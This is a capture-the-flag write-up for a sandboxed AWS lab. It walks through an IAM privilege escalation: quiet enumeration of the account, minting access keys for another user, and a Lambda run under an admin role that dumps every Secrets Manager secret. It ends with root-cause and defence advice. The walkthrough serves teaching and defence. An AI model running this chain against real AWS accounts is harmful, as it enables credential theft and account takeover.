# Mapper (Medium) - AWS IAM privilege escalation

**HackSmarter lab:** https://www.hacksmarter.org/courses/d4c6b154-23be-44ee-b15b-4efb860e053f/take

> **Vulnerability:** an IAM privilege escalation chain. A starting user who can mint access keys for anyone reaches a second user who can pass a privileged role to Lambda; the Lambda then acts as admin.
> **No VM / no VPN** - you are handed an AWS access key + secret and work against a real (sandbox) AWS account. **AWS keys are always redacted here.** The flag value is per-deployment.

## Starting point

Launch the lab -> it provisions and returns an Access Key + Secret for `<start-user>`. Confirm who you are:

```
$ aws sts get-caller-identity
Arn: arn:aws:iam::<acct>:user/<start-user>
```

## Map the IAM graph in one call

The quiet way to find a privesc path is a single `get-account-authorization-details` (returns every user/group/role plus all their policy documents), then analyse it **locally** - no dozens of probing calls for defenders to alert on.

```
$ aws iam get-account-authorization-details > gaad.json
```

Resolving each principal's effective permissions against the known IAM privesc primitives surfaces two useful edges:

```
[user] <start-user>         CreateAccessKey        scope: arn:aws:iam::*:user/*
[user] <lambda-path-user>        PassRole + Lambda      scope: role/<admin-lambda-role>
```

So: **<start-user>** can create access keys for *any* user, and **<lambda-path-user>** can pass an **admin** execution role to a Lambda it creates. Chain them.

## Step 1 - become <lambda-path-user>

`iam:CreateAccessKey` on `*:user/*` means I can mint credentials for the user that holds the Lambda path:

```
$ aws iam create-access-key --user-name <lambda-path-user>
# -> new AccessKeyId / SecretAccessKey (redacted)
```

(New keys take ~10s to go active.)

## Step 2 - pass the admin role to a Lambda

As <lambda-path-user> I deploy a Lambda whose **execution role** is the admin role I'm allowed to pass. The function runs *as that role*, so it can read anything - here, every Secrets Manager secret:

```python
import boto3
def h(e, c):
    sm = boto3.client('secretsmanager'); out = {}
    for s in sm.list_secrets().get('SecretList', []):
        out[s['Name']] = sm.get_secret_value(SecretId=s['ARN']).get('SecretString')
    return out
```

```
$ zip f.zip i.py
$ aws lambda create-function --function-name esc --runtime python3.12 \
    --role arn:aws:iam::<acct>:role/<admin-lambda-role> --handler i.h --zip-file fileb://f.zip
$ aws lambda invoke --function-name esc out.json
$ cat out.json
{"<flag-secret>": "HSM{<redacted - per-deployment>}"}
```

The flag is in Secrets Manager, readable only by the admin role - which the Lambda assumed on my behalf.

## Why it works / root cause

- **`iam:PassRole` is only as safe as what you can pass it to.** `<lambda-path-user>` was never admin, but it could *hand an admin role to a service it controls* (Lambda). PassRole with a broad resource (`*` or an over-privileged role) plus any service that runs code with a passed role (Lambda, EC2, CloudFormation, Glue, ECS) is a full escalation.
- **`iam:CreateAccessKey` on other users** is a lateral-movement primitive - it turns "I can read IAM" into "I can become any user with a weaker guardrail."

## Defence

- Scope `iam:PassRole` to the *exact* role ARNs a principal legitimately needs, never `*`, and keep execution roles least-privilege (an "admin" Lambda role is the real bug here).
- Deny `iam:CreateAccessKey`, `iam:CreateLoginProfile`, `iam:Attach*Policy`, `iam:Put*Policy`, `iam:CreatePolicyVersion`, and `iam:UpdateAssumeRolePolicy` for everyone except a tiny break-glass identity; alert on their use.
- Run an IAM privesc path analysis (PMapper, or an offline `get-account-authorization-details` scan) in CI so these edges are caught before an attacker maps them.
